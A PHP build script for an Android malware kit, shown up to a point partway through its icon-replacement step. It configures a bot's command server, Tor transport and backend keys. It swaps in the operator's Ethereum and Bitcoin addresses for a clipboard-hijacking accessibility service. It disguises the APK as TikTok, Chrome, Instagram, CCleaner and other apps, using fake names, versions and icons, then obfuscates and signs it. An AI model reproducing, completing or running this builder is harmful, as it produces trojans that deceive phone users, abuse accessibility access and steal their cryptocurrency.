<?php
function signApkV2V3($apkPath) {
    if (!file_exists($apkPath)) {
        return;
    }
    $zipalign = '/home/Android/Sdk/build-tools/34.0.0/zipalign';
    $apksigner = '/home/Android/Sdk/build-tools/34.0.0/apksigner';
    $aligned = $apkPath . '.aligned.apk';
    $rc = 0;
    system(escapeshellarg($zipalign) . ' -p -f 4 ' . escapeshellarg($apkPath) . ' ' . escapeshellarg($aligned), $rc);
    if ($rc === 0 && file_exists($aligned)) {
        rename($aligned, $apkPath);
    }
    system(
        escapeshellarg($apksigner) . ' sign --ks /home/key.jks'
        . ' --ks-pass pass:yourpassword --key-pass pass:yourpassword'
        . ' --ks-key-alias my-key-alias'
        . ' --v1-signing-enabled true --v2-signing-enabled true --v3-signing-enabled true '
        . escapeshellarg($apkPath)
    );
}

function replaceInFile($filePath, $search, $replace) {
    if (!file_exists($filePath)) {
        return;
    }
    $content = file_get_contents($filePath);
    if ($content !== false) {
        file_put_contents($filePath, str_replace($search, $replace, $content));
    }
}

error_reporting(E_ALL & ~E_WARNING & ~E_NOTICE);

$ircserver = '';
$nameapp = '';
$accessibilityname = '';
$whitapp = '';
$keybackend = '';
$vector = '';
$tag = '';
$htmlaccessibility_file = '';
$htmlpopup_file = '';
$iconpng_file = '';
$build_inj = '';
$addwaitview = '';
$ignore_debug = '';
$ch_cis = '';
$AssetEncryption = '';
$Rebuild = '';
$NewAlignment = '';
$NewSignature = '';
$RandomManifest = '';
$LibEncryption = '';
$CallIndirection = '';
$MethodOverload = '';
$ResStringEncryption = '';
$ArithmeticBranch = '';
$Reflection = '';
$Reorder = '';
$Goto = '';
$package_xiaomi = '';
$versionapk = '';
$ethereumclip = '';
$bitcoinclip = '';
$securedropper = '';
$changepackageapp = '';
$chagnepackagetwo = '';
$chagnepackageone = '';
$chagnepackagezero = '';
$cryptapk = '';
$obsufapk = '';
$apkprotect = '';
$apkprotecttwo = '';
$httpslinkircs = '';
$appcrt = '';
$sdkmmm = '';
$changepackagebotzero = '';
$changepackagebotone = '';
$changepackagebottwo = '';
$schangepackagebotapp = '';
$obres = '';
$changaccessibilityfile = '';
$transportmode = 'normal';
$proxyhost = '127.0.0.1';
$proxyport = '9050';
$heartbeatsec = '15';
$autosync = '1';
$fallbackurls = '';
$DebugRemoval = '';
$gotoParametr = '';
$AssetEncryptionParametr = '';
$RebuildParametr = '';
$NewAlignmentParametr = '';
$NewSignatureParametr = '';
$RandomManifestParametr = '';
$LibEncryptionParametr = '';
$CallIndirectionParametr = '';
$MethodOverloadParametr = '';
$ResStringEncryptionParametr = '';
$ArithmeticBranchParametr = '';
$ReflectionParametr = '';
$ReorderParametr = '';
$DebugRemovalParametr = '';

$args = $_SERVER['argv'];

foreach ($args as $arg) {

    $parts = explode('=', $arg, 2);
    
    if ($parts[0] === 'ircserver') {
        $ircserver = $parts[1];
    } elseif ($parts[0] === 'nameapp') {
        $nameapp = $parts[1];
    } elseif ($parts[0] === 'accessibilityname') {
        $accessibilityname = $parts[1];
    } elseif ($parts[0] === 'whitapp') {
        $whitapp = $parts[1];
    } elseif ($parts[0] === 'keybackend') {
        $keybackend = $parts[1];
    } elseif ($parts[0] === 'vector') {
        $vector = $parts[1];
    } elseif ($parts[0] === 'tag') {
        $tag = $parts[1];
    } elseif ($parts[0] === 'htmlaccessibility') {
        $htmlaccessibility_file = $parts[1];       
    } elseif ($parts[0] === 'htmlpopup') {
        $htmlpopup_file = $parts[1];             
    } elseif ($parts[0] === 'icon') {
        $iconpng_file = $parts[1];
    } elseif ($parts[0] === 'build_inj') {
        $build_inj = $parts[1];
    } elseif ($parts[0] === 'addwaitview') {
        $addwaitview = $parts[1];    
    } elseif ($parts[0] === 'ignore_debug') {
        $ignore_debug = $parts[1];           
    } elseif ($parts[0] === 'ch_cis') {
        $ch_cis = $parts[1];      
    } elseif ($parts[0] === 'AssetEncryption') {
        $AssetEncryption = $parts[1];  
    } elseif ($parts[0] === 'Rebuild') {
        $Rebuild = $parts[1];  
    } elseif ($parts[0] === 'NewAlignment') {
        $NewAlignment = $parts[1]; 
    } elseif ($parts[0] === 'NewSignature') {
        $NewSignature = $parts[1];  
    } elseif ($parts[0] === 'RandomManifest') {
        $RandomManifest = $parts[1];  
    } elseif ($parts[0] === 'LibEncryption') {
        $LibEncryption = $parts[1];  
    } elseif ($parts[0] === 'CallIndirection') {
        $CallIndirection = $parts[1];  
    } elseif ($parts[0] === 'MethodOverload') {
        $MethodOverload = $parts[1]; 
    } elseif ($parts[0] === 'ResStringEncryption') {
        $ResStringEncryption = $parts[1];  
    } elseif ($parts[0] === 'ArithmeticBranch') {
        $ArithmeticBranch = $parts[1];  
    } elseif ($parts[0] === 'Reflection') {
        $Reflection = $parts[1];        
    } elseif ($parts[0] === 'Reorder') {
        $Reorder = $parts[1];     
    } elseif ($parts[0] === 'Goto') {
        $Goto = $parts[1];   
    } elseif ($parts[0] === 'package_xiaomi') {
        $package_xiaomi = $parts[1];                                                                                                                               
    } elseif ($parts[0] === 'versionapk') {
        $versionapk = $parts[1];                                                                                                                                   
    } elseif ($parts[0] === 'ethereumclip') {
        $ethereumclip = $parts[1];   
    } elseif ($parts[0] === 'bitcoinclip') {
        $bitcoinclip = $parts[1];   
    } elseif ($parts[0] === 'securedropper') {
        $securedropper = $parts[1]; 	
    } elseif ($parts[0] === 'changepackageapp') {
        $changepackageapp = $parts[1]; 	
    } elseif ($parts[0] === 'chagnepackagetwo') {
        $chagnepackagetwo = $parts[1]; 		
    } elseif ($parts[0] === 'chagnepackageone') {
        $chagnepackageone = $parts[1]; 			
    } elseif ($parts[0] === 'chagnepackagezero') {
        $chagnepackagezero = $parts[1]; 			
    } elseif ($parts[0] === 'cryptapk') {
        $cryptapk = $parts[1]; 		
    } elseif ($parts[0] === 'obsufapk') {
        $obsufapk = $parts[1]; 			
    } elseif ($parts[0] === 'apkprotect') {
        $apkprotect = $parts[1]; 	 
    } elseif ($parts[0] === 'apkprotecttwo') {
        $apkprotecttwo = $parts[1]; 
    } elseif ($parts[0] === 'httpslinkircs') {
        $httpslinkircs = $parts[1];		
    } elseif ($parts[0] === 'appcrt') {
        $appcrt = $parts[1];		
    } elseif ($parts[0] === 'sdkmmm') {
        $sdkmmm = $parts[1];		
    } elseif ($parts[0] === 'changepackagebotzero') {
        $changepackagebotzero = $parts[1];		
    } elseif ($parts[0] === 'changepackagebotone') {
        $changepackagebotone = $parts[1];		
    } elseif ($parts[0] === 'changepackagebottwo') {
        $changepackagebottwo = $parts[1];	
    } elseif ($parts[0] === 'schangepackagebotapp') {
        $schangepackagebotapp = $parts[1];
    } elseif ($parts[0] === 'obres') {
        $obres = $parts[1];	
    } elseif ($parts[0] === 'changaccessibilityfile') {
        $changaccessibilityfile = $parts[1];
    } elseif ($parts[0] === 'transportmode') {
        $transportmode = strtolower(trim($parts[1]));
    } elseif ($parts[0] === 'proxyhost') {
        $proxyhost = trim($parts[1]);
    } elseif ($parts[0] === 'proxyport') {
        $proxyport = trim($parts[1]);
    } elseif ($parts[0] === 'heartbeatsec') {
        $heartbeatsec = trim($parts[1]);
    } elseif ($parts[0] === 'autosync') {
        $autosync = trim($parts[1]);
    } elseif ($parts[0] === 'fallbackurls') {
        $fallbackurls = trim($parts[1]);
    }
}

if (file_exists('tmp')) {
    shell_exec('rm -rf tmp');
}
mkdir('tmp', 0777);
chmod('tmp', 0777);
shell_exec('cp -rf /home/apk/mmm_32 /var/www/html/tmp/scr');
shell_exec('mkdir /var/www/html/tmp/icon');
shell_exec('mkdir /var/www/html/tmp/html');
shell_exec('chmod 777 /var/www/html/tmp/html');
shell_exec('rm /var/www/html/new_names.txt');
shell_exec('rm /var/www/html/scriptbase64.sh');
shell_exec('rm -rf /var/www/html/Obfuscapk/src/rel');
shell_exec('rm /var/www/html/htmlaccessibility.txt');
shell_exec('rm /var/www/html/htmlpopup.txt');
chmod('/var/www/html/tmp/scr/gradlew', 0777);

#-27-28
if ($sdkmmm === '858822') {
shell_exec('rm -rf /var/www/html/tmp/scr');
shell_exec('cp -rf /home/apk/mmm_28 /var/www/html/tmp/scr');
chmod('/var/www/html/tmp/scr/gradlew', 0777);
}	


#-29-31-Default
if ($sdkmmm === '343534') {
shell_exec('rm -rf /var/www/html/tmp/scr');
shell_exec('cp -rf /home/apk/mmm_32 /var/www/html/tmp/scr');
chmod('/var/www/html/tmp/scr/gradlew', 0777);
}	

#-30-34
if ($sdkmmm === '549539') {
shell_exec('rm -rf /var/www/html/tmp/scr');
shell_exec('cp -rf /home/apk/mmm_34 /var/www/html/tmp/scr');
chmod('/var/www/html/tmp/scr/gradlew', 0777);
}	


shell_exec("cd /var/www/html/tmp/scr/ && chmod +x ./gradlew");


if ($changaccessibilityfile === '124539') {
shell_exec('rm -f /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/accessppp/AccessibilityServiceQ.kt');
shell_exec('cp -rf /home/apk/kotlin/AccessibilityServiceQ.kt /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/accessppp/AccessibilityServiceQ.kt');	

}

if (file_exists('1.png')) {
    rename('1.png', '/var/www/html/tmp/icon/icon.png');
}

if (file_exists('1.html')) {
    base64_file_to_long_lines("1.html", "/var/www/html/htmlpopup.txt");
    unlink('1.html');
} else {
    file_put_contents('/var/www/html/htmlpopup.txt', '');
}

if (file_exists('2.html')) {
    base64_file_to_long_lines("2.html", "/var/www/html/htmlaccessibility.txt");
    unlink('2.html');
} else {
    file_put_contents('/var/www/html/htmlaccessibility.txt', '');
}

function base64_file_to_long_lines($input_file, $output_file) {

    $input_data = file_get_contents($input_file);
    
    $base64_data = base64_encode($input_data);
    
    file_put_contents($output_file, $base64_data);
}


function generateRandomString($length = 12) {
    $characters = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ';
    $randomString = '';
    
    for ($i = 0; $i < $length; $i++) {
        $randomString .= $characters[rand(0, strlen($characters) - 1)];
    }

    return $randomString;
}

$packagebotone = generateRandomString();
$packagebottwo = generateRandomString();

$apkSuffix = (isset($transportmode) && $transportmode === 'tor') ? '_tor_release.apk' : '_release.apk';
$apk = generateRandomString() . "_{$nameapp}" . $apkSuffix;

$packageappone = generateRandomString();
$packageapptwo = generateRandomString();
$ACL = generateRandomString();


$targetFileHtmlAccessibility = '/var/www/html/tmp/html/accessibilityservice.html';


if ($build_inj === '1') {
    shell_exec("rm /var/www/html/tmp/scr/app/build.gradle");
    shell_exec("rm /var/www/html/tmp/scr/bot/build.gradle");    
    shell_exec("cp /var/www/html/buildinjgr/app/build.gradle tmp/scr/app/");
    shell_exec("cp /var/www/html/buildinjgr/bot/build.gradle tmp/scr/bot/");    
}


if ($addwaitview === '2') {
    system("python3 /var/www/html/addwaitview.py");    
}


if ($ignore_debug === '3') {
    system("python3 /var/www/html/ingore_debug.py");    
}

if ($ch_cis === '4') {
    system("python3 /var/www/html/ch_cis.py");    
}

#Obsuf

if ($DebugRemoval === '10') {
    $DebugRemovalParametr = '-o DebugRemoval';   
}


if ($Goto === '11') {
    $gotoParametr = '-o Goto';   
}

if ($AssetEncryption === '13') {
    $AssetEncryptionParametr = '-o AssetEncryption';   
}

if ($Rebuild === '14') {
    $RebuildParametr = '-o Rebuild';   
}

if ($NewAlignment === '15') {
    $NewAlignmentParametr = '-o NewAlignment';   
}

if ($NewSignature === '16') {
    $NewSignatureParametr = '-o NewSignature';   
}

if ($RandomManifest === '17') {
    $RandomManifestParametr = '-o RandomManifest';   
}

if ($LibEncryption === '18') {
    $LibEncryptionParametr = '-o LibEncryption';   
}

if ($CallIndirection === '19') {
    $CallIndirectionParametr = '-o CallIndirection';   
}

if ($MethodOverload === '20') {
    $MethodOverloadParametr = '-o MethodOverload';   
}

if ($ResStringEncryption === '21') {
    $ResStringEncryptionParametr = '-o ResStringEncryption';   
}

if ($ArithmeticBranch === '22') {
    $ArithmeticBranchParametr = '-o ArithmeticBranch';   
}

if ($Reflection === '23') {
    $ReflectionParametr = '-o Reflection';   
}

if ($Reorder === '24') {
    $ReorderParametr = '-o Reorder';   
}



system("python3 /var/www/html/changer.py");



$constantsFile = '/var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/globp/Constantsfd.kt';
$botManifest = '/var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml';
$appManifest = '/var/www/html/tmp/scr/app/src/main/AndroidManifest.xml';
$appGradle = '/var/www/html/tmp/scr/app/build.gradle';
$main2File = '/var/www/html/tmp/scr/app/src/main/java/com/tencent/mm/Main2.kt';
$accessFile = '/var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/accessppp/AccessibilityServiceQ.kt';

$resolvedServer = '';
if (!empty($ircserver)) {
    $resolvedServer = preg_match('#^https?://#i', $ircserver) ? $ircserver : ('http://' . $ircserver);
}
if (!empty($fallbackurls)) {
    $extras = array_filter(array_map('trim', explode(';', $fallbackurls)));
    $normExtras = array_map(function($u) {
        return preg_match('#^https?://#i', $u) ? $u : ('http://' . $u);
    }, $extras);
    if (!empty($normExtras)) {
        $resolvedServer = ($resolvedServer !== '' ? ($resolvedServer . ';') : '') . implode(';', $normExtras);
    }
}
if ($resolvedServer !== '') {
    replaceInFile($constantsFile, 'glink', $resolvedServer);
}
$resolvedTransport = (isset($transportmode) && $transportmode === 'tor') ? 'tor' : 'normal';
$resolvedProxyHost = !empty($proxyhost) ? $proxyhost : '127.0.0.1';
$resolvedProxyPort = (!empty($proxyport) && ctype_digit((string)$proxyport)) ? (string)$proxyport : '9050';
$resolvedHeartbeat = (!empty($heartbeatsec) && ctype_digit((string)$heartbeatsec)) ? (string)$heartbeatsec : '15';
$resolvedAutoSync = (isset($autosync) && $autosync === '0') ? '0' : '1';
replaceInFile($constantsFile, '%INSERT_TRANSPORT_MODE%', $resolvedTransport);
replaceInFile($constantsFile, '%INSERT_PROXY_HOST%', $resolvedProxyHost);
replaceInFile($constantsFile, '%INSERT_PROXY_PORT%', $resolvedProxyPort);
replaceInFile($constantsFile, '%INSERT_HEARTBEAT_SEC%', $resolvedHeartbeat);
replaceInFile($constantsFile, '%INSERT_AUTO_SYNC%', $resolvedAutoSync);
if (!empty($keybackend)) {
    replaceInFile($constantsFile, '%INSERT_KEY_HERE%', $keybackend);
}
if (!empty($vector)) {
    replaceInFile($constantsFile, '%INSERT_INITIAL_KEY_HERE%', $vector);
}
if (!empty($tag)) {
    replaceInFile($constantsFile, '%INSERT_TAG_HERE%', $tag);
}

if (!empty($versionapk)) {
    replaceInFile($appGradle, '"1.1"', '"' . $versionapk . '"');
}

#TikTokApp
if ($appcrt === '4333') {
system("sed -i 's/%INSERT_ACCESS1_HERE%/TikTok/g' /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/globp/Constantsfd.kt");
system("sed -i 's/%INSERT_ACCESS2_HERE%/TikTok/g' /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/globp/Constantsfd.kt");
system("sed -i 's/1.1/33.9.4/g' /var/www/html/tmp/scr/app/build.gradle");
system("sed -i 's/HookAPP/TikTok/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/%INSERT_SERVICE_ACCESSIBILITY%/TikTok/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/HookAPPAdmin/TikTok/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/HookAPP/TikTok/g' /var/www/html/tmp/scr/app/src/main/AndroidManifest.xml");

}


#ChromeApp
if ($appcrt === '4340') {
system("sed -i 's/%INSERT_ACCESS1_HERE%/Chrome/g' /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/globp/Constantsfd.kt");
system("sed -i 's/%INSERT_ACCESS2_HERE%/Chrome/g' /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/globp/Constantsfd.kt");
system("sed -i 's/1.1/122.0.6261.119/g' /var/www/html/tmp/scr/app/build.gradle");
system("sed -i 's/HookAPP/Chrome/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/%INSERT_SERVICE_ACCESSIBILITY%/Chrome/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/HookAPPAdmin/Chrome/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/HookAPP/Chrome/g' /var/www/html/tmp/scr/app/src/main/AndroidManifest.xml");

}


#Instagram
if ($appcrt === '4350') {
system("sed -i 's/%INSERT_ACCESS1_HERE%/Instagram/g' /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/globp/Constantsfd.kt");
system("sed -i 's/%INSERT_ACCESS2_HERE%/Instagram/g' /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/globp/Constantsfd.kt");
system("sed -i 's/1.1/323.0.0.35.65/g' /var/www/html/tmp/scr/app/build.gradle");
system("sed -i 's/HookAPP/Instagram/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/%INSERT_SERVICE_ACCESSIBILITY%/Instagram/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/HookAPPAdmin/Instagram/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/HookAPP/Instagram/g' /var/www/html/tmp/scr/app/src/main/AndroidManifest.xml");

}


#PornHubApp
if ($appcrt === '4360') {
system("sed -i 's/%INSERT_ACCESS1_HERE%/PornHub/g' /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/globp/Constantsfd.kt");
system("sed -i 's/%INSERT_ACCESS2_HERE%/PornHub/g' /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/globp/Constantsfd.kt");
system("sed -i 's/1.1/4.3.2/g' /var/www/html/tmp/scr/app/build.gradle");
system("sed -i 's/HookAPP/PornHub/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/%INSERT_SERVICE_ACCESSIBILITY%/PornHub/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/HookAPPAdmin/PornHub/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/HookAPP/PornHub/g' /var/www/html/tmp/scr/app/src/main/AndroidManifest.xml");

}


#ES File Explorer
if ($appcrt === '4370') {
system("sed -i 's/%INSERT_ACCESS1_HERE%/ES File Explorer/g' /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/globp/Constantsfd.kt");
system("sed -i 's/%INSERT_ACCESS2_HERE%/ES File Explorer/g' /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/globp/Constantsfd.kt");
system("sed -i 's/1.1/4.3.2/g' /var/www/html/tmp/scr/app/build.gradle");
system("sed -i 's/HookAPP/ES File Explorer/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/%INSERT_SERVICE_ACCESSIBILITY%/ES File Explorer/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/HookAPPAdmin/ES File Explorer/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/HookAPP/ES File Explorer/g' /var/www/html/tmp/scr/app/src/main/AndroidManifest.xml");

}

#CCleaner
if ($appcrt === '4380') {
system("sed -i 's/%INSERT_ACCESS1_HERE%/CCleaner/g' /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/globp/Constantsfd.kt");
system("sed -i 's/%INSERT_ACCESS2_HERE%/CCleaner/g' /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz/globp/Constantsfd.kt");
system("sed -i 's/1.1/24.05.0/g' /var/www/html/tmp/scr/app/build.gradle");
system("sed -i 's/HookAPP/CCleaner/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/%INSERT_SERVICE_ACCESSIBILITY%/CCleaner/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/HookAPPAdmin/CCleaner/g' /var/www/html/tmp/scr/bot/src/main/AndroidManifest.xml");
system("sed -i 's/HookAPP/CCleaner/g' /var/www/html/tmp/scr/app/src/main/AndroidManifest.xml");

}


replaceInFile($constantsFile, '%INSERT_ACCESS1_HERE%', $accessibilityname ?? '');
replaceInFile($constantsFile, '%INSERT_ACCESS2_HERE%', $accessibilityname ?? '');

replaceInFile($botManifest, 'HookAPPAdmin', $nameapp ?? 'HookAPP');
replaceInFile($botManifest, 'HookAPP', $nameapp ?? 'HookAPP');
replaceInFile($botManifest, '%INSERT_SERVICE_ACCESSIBILITY%', $accessibilityname ?? 'Accessibility');
replaceInFile($main2File, '%INSERT_APP_TO_START_HERE%', $whitapp ?? '');
replaceInFile($appManifest, 'HookAPP', $nameapp ?? 'HookAPP');

if (!empty($ethereumclip)) {
    replaceInFile($accessFile, '0x3Cf7d4A8D30035Af83058371f0C6D4369B5024Ca', $ethereumclip);
}
if (!empty($bitcoinclip)) {
    replaceInFile($accessFile, 'bc1ql34xd8ynty3myfkwaf8jqeth0p4fxkxg673vlf', $bitcoinclip);
}

if (file_exists('/var/www/html/tmp/icon/icon.png')) {
    system("convert /var/www/html/tmp/icon/icon.png -resize 72x72   /var/www/html/tmp/scr/bot/src/main/res/mipmap-hdpi/ic_launcher.png");
    system("convert /var/www/html/tmp/icon/icon.png -resize 48x48   /var/www/html/tmp/scr/bot/src/main/res/mipmap-mdpi/ic_launcher.png");
    system("convert /var/www/html/tmp/icon/icon.png -resize 96x96   /var/www/html/tmp/scr/bot/src/main/res/mipmap-xhdpi/ic_launcher.png");
    system("convert /var/www/html/tmp/icon/icon.png -resize 144x144 /var/www/html/tmp/scr/bot/src/main/res/mipmap-xxhdpi/ic_launcher.png");
    system("convert /var/www/html/tmp/icon/icon.png -resize 192x192 /var/www/html/tmp/scr/bot/src/main/res/mipmap-xxxhdpi/ic_launcher.png");

    system("convert /var/www/html/tmp/icon/icon.png -resize 72x72   /var/www/html/tmp/scr/app/src/main/res/mipmap-hdpi/ic_launcher.png");
    system("convert /var/www/html/tmp/icon/icon.png -resize 48x48   /var/www/html/tmp/scr/app/src/main/res/mipmap-mdpi/ic_launcher.png");
    system("convert /var/www/html/tmp/icon/icon.png -resize 96x96   /var/www/html/tmp/scr/app/src/main/res/mipmap-xhdpi/ic_launcher.png");
    system("convert /var/www/html/tmp/icon/icon.png -resize 144x144 /var/www/html/tmp/scr/app/src/main/res/mipmap-xxhdpi/ic_launcher.png");
    system("convert /var/www/html/tmp/icon/icon.png -resize 192x192 /var/www/html/tmp/scr/app/src/main/res/mipmap-xxxhdpi/ic_launcher.png");
}

#TikTokAppChangeIcon
if ($appcrt === '4333') {
system("convert /home/apk/icons/tiktok.png -resize 72x72   /var/www/html/tmp/scr/bot/src/main/res/mipmap-hdpi/ic_launcher.png");
system("convert /home/apk/icons/tiktok.png -resize 48x84   /var/www/html/tmp/scr/bot/src/main/res/mipmap-mdpi/ic_launcher.png");
system("convert /home/apk/icons/tiktok.png -resize 96x96   /var/www/html/tmp/scr/bot/src/main/res/mipmap-xhdpi/ic_launcher.png");
system("convert /home/apk/icons/tiktok.png -resize 144x144 /var/www/html/tmp/scr/bot/src/main/res/mipmap-xxhdpi/ic_launcher.png");
system("convert /home/apk/icons/tiktok.png -resize 192x192 /var/www/html/tmp/scr/bot/src/main/res/mipmap-xxxhdpi/ic_launcher.png");

system("convert /home/apk/icons/tiktok.png -resize 72x72   /var/www/html/tmp/scr/app/src/main/res/mipmap-hdpi/ic_launcher.png");
system("convert /home/apk/icons/tiktok.png -resize 48x84   /var/www/html/tmp/scr/app/src/main/res/mipmap-mdpi/ic_launcher.png");
system("convert /home/apk/icons/tiktok.png -resize 96x96   /var/www/html/tmp/scr/app/src/main/res/mipmap-xhdpi/ic_launcher.png");
system("convert /home/apk/icons/tiktok.png -resize 144x144 /var/www/html/tmp/scr/app/src/main/res/mipmap-xxhdpi/ic_launcher.png");
system("convert /home/apk/icons/tiktok.png -resize 192x192 /var/www/html/tmp/scr/app/src/main/res/mipmap-xxxhdpi/ic_launcher.png");

}

#ChromeAppChangeIcon
if ($appcrt === '4340') {
system("convert /home/apk/icons/chrome.png -resize 72x72   /var/www/html/tmp/scr/bot/src/main/res/mipmap-hdpi/ic_launcher.png");
system("convert /home/apk/icons/chrome.png -resize 48x84   /var/www/html/tmp/scr/bot/src/main/res/mipmap-mdpi/ic_launcher.png");
system("convert /home/apk/icons/chrome.png -resize 96x96   /var/www/html/tmp/scr/bot/src/main/res/mipmap-xhdpi/ic_launcher.png");
system("convert /home/apk/icons/chrome.png -resize 144x144 /var/www/html/tmp/scr/bot/src/main/res/mipmap-xxhdpi/ic_launcher.png");
system("convert /home/apk/icons/chrome.png -resize 192x192 /var/www/html/tmp/scr/bot/src/main/res/mipmap-xxxhdpi/ic_launcher.png");

system("convert /home/apk/icons/chrome.png -resize 72x72   /var/www/html/tmp/scr/app/src/main/res/mipmap-hdpi/ic_launcher.png");
system("convert /home/apk/icons/chrome.png -resize 48x84   /var/www/html/tmp/scr/app/src/main/res/mipmap-mdpi/ic_launcher.png");
system("convert /home/apk/icons/chrome.png -resize 96x96   /var/www/html/tmp/scr/app/src/main/res/mipmap-xhdpi/ic_launcher.png");
system("convert /home/apk/icons/chrome.png -resize 144x144 /var/www/html/tmp/scr/app/src/main/res/mipmap-xxhdpi/ic_launcher.png");
system("convert /home/apk/icons/chrome.png -resize 192x192 /var/www/html/tmp/scr/app/src/main/res/mipmap-xxxhdpi/ic_launcher.png");

}


#InstagramAppChangeIcon
if ($appcrt === '4350') {
system("convert /home/apk/icons/instagram.png -resize 72x72   /var/www/html/tmp/scr/bot/src/main/res/mipmap-hdpi/ic_launcher.png");
system("convert /home/apk/icons/instagram.png -resize 48x84   /var/www/html/tmp/scr/bot/src/main/res/mipmap-mdpi/ic_launcher.png");
system("convert /home/apk/icons/instagram.png -resize 96x96   /var/www/html/tmp/scr/bot/src/main/res/mipmap-xhdpi/ic_launcher.png");
system("convert /home/apk/icons/instagram.png -resize 144x144 /var/www/html/tmp/scr/bot/src/main/res/mipmap-xxhdpi/ic_launcher.png");
system("convert /home/apk/icons/instagram.png -resize 192x192 /var/www/html/tmp/scr/bot/src/main/res/mipmap-xxxhdpi/ic_launcher.png");

system("convert /home/apk/icons/instagram.png -resize 72x72   /var/www/html/tmp/scr/app/src/main/res/mipmap-hdpi/ic_launcher.png");
system("convert /home/apk/icons/instagram.png -resize 48x84   /var/www/html/tmp/scr/app/src/main/res/mipmap-mdpi/ic_launcher.png");
system("convert /home/apk/icons/instagram.png -resize 96x96   /var/www/html/tmp/scr/app/src/main/res/mipmap-xhdpi/ic_launcher.png");
system("convert /home/apk/icons/instagram.png -resize 144x144 /var/www/html/tmp/scr/app/src/main/res/mipmap-xxhdpi/ic_launcher.png");
system("convert /home/apk/icons/instagram.png -resize 192x192 /var/www/html/tmp/scr/app/src/main/res/mipmap-xxxhdpi/ic_launcher.png");

}

#PornhubAppChangeIcon
if ($appcrt === '4360') {
system("convert /home/apk/icons/pornhub.png -resize 72x72   /var/www/html/tmp/scr/bot/src/main/res/mipmap-hdpi/ic_launcher.png");
system("convert /home/apk/icons/pornhub.png -resize 48x84   /var/www/html/tmp/scr/bot/src/main/res/mipmap-mdpi/ic_launcher.png");
system("convert /home/apk/icons/pornhub.png -resize 96x96   /var/www/html/tmp/scr/bot/src/main/res/mipmap-xhdpi/ic_launcher.png");
system("convert /home/apk/icons/pornhub.png -resize 144x144 /var/www/html/tmp/scr/bot/src/main/res/mipmap-xxhdpi/ic_launcher.png");
system("convert /home/apk/icons/pornhub.png -resize 192x192 /var/www/html/tmp/scr/bot/src/main/res/mipmap-xxxhdpi/ic_launcher.png");

system("convert /home/apk/icons/pornhub.png -resize 72x72   /var/www/html/tmp/scr/app/src/main/res/mipmap-hdpi/ic_launcher.png");
system("convert /home/apk/icons/pornhub.png -resize 48x84   /var/www/html/tmp/scr/app/src/main/res/mipmap-mdpi/ic_launcher.png");
system("convert /home/apk/icons/pornhub.png -resize 96x96   /var/www/html/tmp/scr/app/src/main/res/mipmap-xhdpi/ic_launcher.png");
system("convert /home/apk/icons/pornhub.png -resize 144x144 /var/www/html/tmp/scr/app/src/main/res/mipmap-xxhdpi/ic_launcher.png");
system("convert /home/apk/icons/pornhub.png -resize 192x192 /var/www/html/tmp/scr/app/src/main/res/mipmap-xxxhdpi/ic_launcher.png");

}

#ESFileExplorerAppChangeIcon
if ($appcrt === '4370') {
system("convert /home/apk/icons/esfileexplorer.png -resize 72x72   /var/www/html/tmp/scr/bot/src/main/res/mipmap-hdpi/ic_launcher.png");
system("convert /home/apk/icons/esfileexplorer.png -resize 48x84   /var/www/html/tmp/scr/bot/src/main/res/mipmap-mdpi/ic_launcher.png");
system("convert /home/apk/icons/esfileexplorer.png -resize 96x96   /var/www/html/tmp/scr/bot/src/main/res/mipmap-xhdpi/ic_launcher.png");
system("convert /home/apk/icons/esfileexplorer.png -resize 144x144 /var/www/html/tmp/scr/bot/src/main/res/mipmap-xxhdpi/ic_launcher.png");
system("convert /home/apk/icons/esfileexplorer.png -resize 192x192 /var/www/html/tmp/scr/bot/src/main/res/mipmap-xxxhdpi/ic_launcher.png");

system("convert /home/apk/icons/esfileexplorer.png -resize 72x72   /var/www/html/tmp/scr/app/src/main/res/mipmap-hdpi/ic_launcher.png");
system("convert /home/apk/icons/esfileexplorer.png -resize 48x84   /var/www/html/tmp/scr/app/src/main/res/mipmap-mdpi/ic_launcher.png");
system("convert /home/apk/icons/esfileexplorer.png -resize 96x96   /var/www/html/tmp/scr/app/src/main/res/mipmap-xhdpi/ic_launcher.png");
